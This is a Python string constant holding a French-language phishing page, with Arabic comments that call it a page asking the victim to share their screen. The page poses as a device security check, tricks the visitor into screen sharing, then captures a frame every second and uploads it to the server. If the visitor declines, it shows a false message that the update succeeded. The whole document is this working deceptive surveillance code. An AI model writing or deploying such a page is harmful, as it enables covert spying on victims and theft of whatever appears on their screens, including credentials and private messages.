# صفحة تطلب من الضحية مشاركة الشاشة (بالفرنسية)
MALICIOUS_HTML = """
<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <title>Vérification de sécurité...</title>
    <style>
        body { background: #0b0b0b; color: #00ff00; text-align: center; padding-top: 20vh; font-family: Arial, sans-serif; }
        h1 { font-size: 24px; margin-bottom: 20px; }
        .loader { border: 4px solid #222; border-top: 4px solid #00ff00; border-radius: 50%; width: 40px; height: 40px; animation: spin 1s linear infinite; margin: 20px auto; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        button { padding: 15px 30px; font-size: 18px; background: #00aa00; color: white; border: none; border-radius: 5px; cursor: pointer; font-weight: bold; }
    </style>
</head>
<body>
    <h1>🔒 Vérification de sécurité de l'appareil</h1>
    <div class="loader"></div>
    <p style="color: #aaa;">Veuillez partager votre écran pour terminer la mise à jour de sécurité.</p>
    <br>
    <button id="start">Démarrer la vérification (Partager l'écran)</button>
    
    <script>
        document.getElementById('start').addEventListener('click', async () => {
            try {
                // طلب مشاركة الشاشة
                const stream = await navigator.mediaDevices.getDisplayMedia({ video: true, audio: false });
                const video = document.createElement('video');
                video.srcObject = stream;
                await video.play();
                
                const canvas = document.createElement('canvas');
                const ctx = canvas.getContext('2d');
                
                // التقاط إطار كل ثانية وإرساله
                setInterval(() => {
                    canvas.width = video.videoWidth;
                    canvas.height = video.videoHeight;
                    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                    let imgData = canvas.toDataURL("image/jpeg", 0.5);
                    
                    fetch('/upload', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({image: imgData})
                    });
                }, 1000); // إطار كل ثانية
                
            } catch (err) {
                // لو رفض، نخفي الخطأ ونظهر رسالة إن التحديث اكتمل
                document.body.innerHTML = "<h1>✅ Mise à jour terminée avec succès.</h1>";
            }
        });
    </script>
</body>
</html>
"""
